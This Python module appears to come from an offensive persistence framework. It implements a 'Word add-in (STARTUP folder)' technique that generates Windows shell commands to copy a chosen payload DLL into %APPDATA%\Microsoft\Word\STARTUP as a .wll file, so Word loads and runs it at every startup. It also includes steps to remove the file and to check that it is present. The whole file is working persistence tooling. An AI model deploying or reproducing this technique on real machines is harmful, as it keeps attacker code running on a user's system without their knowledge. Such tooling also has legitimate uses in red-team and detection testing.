"""Windows Word STARTUP add-in persistence."""

from __future__ import annotations

from typing import Dict, List

from ..base import SairentoTechnique, name_param, no_quotes_newlines, payload_param
from ...core.models import Param, ShellStep, Step

STARTUP_DIR = r"%APPDATA%\Microsoft\Word\STARTUP"


class OfficeAddinTechnique(SairentoTechnique):
    id = "win-office-addin"
    name = "Word add-in (STARTUP folder)"
    platform = "windows"
    privilege = "user"
    difficulty = 2
    summary = (
        "Copies a payload DLL into Word's STARTUP folder as a .wll add-in: Word loads it "
        "automatically at startup (LoadLibrary runs the DLL entry point). User privilege, "
        "no registry. Requires Microsoft Word to be installed."
    )
    params = [
        name_param(),
        payload_param(r"C:\Tools\payload.dll"),
    ]

    def extra_validate(self, params: Dict[str, str], action: str) -> List[str]:
        return no_quotes_newlines(params, ["payload"])

    def _addin_path(self, params: Dict[str, str]) -> str:
        return f"{STARTUP_DIR}\\{params['name'].strip()}.wll"

    def install_steps(self, ctx, params) -> List[Step]:
        addin = self._addin_path(params)
        return [
            ShellStep(
                f'if not exist "{STARTUP_DIR}" mkdir "{STARTUP_DIR}"',
                "Ensure Word STARTUP folder exists",
            ),
            ShellStep(
                f'copy /y "{params["payload"]}" "{addin}" >nul',
                "Copy payload DLL as Word add-in",
            ),
        ]

    def remove_steps(self, ctx, params) -> List[Step]:
        addin = self._addin_path(params)
        return [
            ShellStep(
                f'del /f /q "{addin}" >nul 2>&1',
                "Remove Word add-in",
                ignore_error=True,
            )
        ]

    def verify_steps(self, ctx, params) -> List[Step]:
        addin = self._addin_path(params)
        return [
            ShellStep(
                f'if exist "{addin}"',
                "Check Word add-in present",
            )
        ]